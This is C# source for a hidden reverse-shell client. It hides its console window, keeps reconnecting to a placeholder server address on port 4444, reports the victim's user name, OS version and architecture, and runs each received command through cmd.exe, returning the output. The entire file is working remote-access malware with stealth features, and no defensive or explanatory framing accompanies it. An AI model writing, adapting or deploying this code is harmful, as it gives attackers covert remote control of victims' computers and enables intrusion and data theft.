using System;
using System.Text;
using System.IO;
using System.Net.Sockets;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;

namespace Client
{
    class Program
    {
        // P/Invoke to hide console window
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        const int SW_HIDE = 0;

        static void Main(string[] args)
        {
            // Hide the console window
            var handle = GetConsoleWindow();
            ShowWindow(handle, SW_HIDE);

            string host = "__SERVER_IP__";
            int port = 4444; // Replace 12345 with your actual server port
            
            while (true) // Keep trying to connect
            {
                try
                {
                    using (TcpClient client = new TcpClient(host, port))
                    {
                        using (Stream stream = client.GetStream())
                        {
                            using (StreamReader rdr = new StreamReader(stream, Encoding.UTF8))
                            {
                                using (StreamWriter wtr = new StreamWriter(stream, Encoding.UTF8) { AutoFlush = true })
                                {
                                    // Send client info first
                                    string osVersion = Environment.OSVersion.VersionString;
                                    string userName = Environment.UserName;
                                    string arch = Environment.Is64BitOperatingSystem ? "x64" : "x86";
                                    wtr.WriteLine($"INFO|{userName}|{osVersion}|{arch}");

                                    while (true)
                                    {
                                        string command = rdr.ReadLine();
                                        if (string.IsNullOrEmpty(command))
                                        {
                                            break; // Server disconnected
                                        }

                                        string output = ExecuteCommand(command);
                                        wtr.WriteLine(output);
                                    }
                                }
                            }
                        }
                    }
                }
                catch
                {
                    // Connection failed or lost, wait 5 seconds before retrying
                    Thread.Sleep(5000);
                }
            }
        }

        private static string ExecuteCommand(string command)
        {
            try
            {
                ProcessStartInfo procStartInfo = new ProcessStartInfo("cmd", "/c " + command)
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                using (Process process = new Process { StartInfo = procStartInfo })
                {
                    process.Start();

                    // Read output and error streams
                    string result = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();
                    
                    process.WaitForExit();

                    if (!string.IsNullOrEmpty(error))
                    {
                        return $"ERROR: {error}";
                    }
                    return result;
                }
            }
            catch (Exception e)
            {
                return $"Exception during command execution: {e.Message}";
            }
        }
    }
}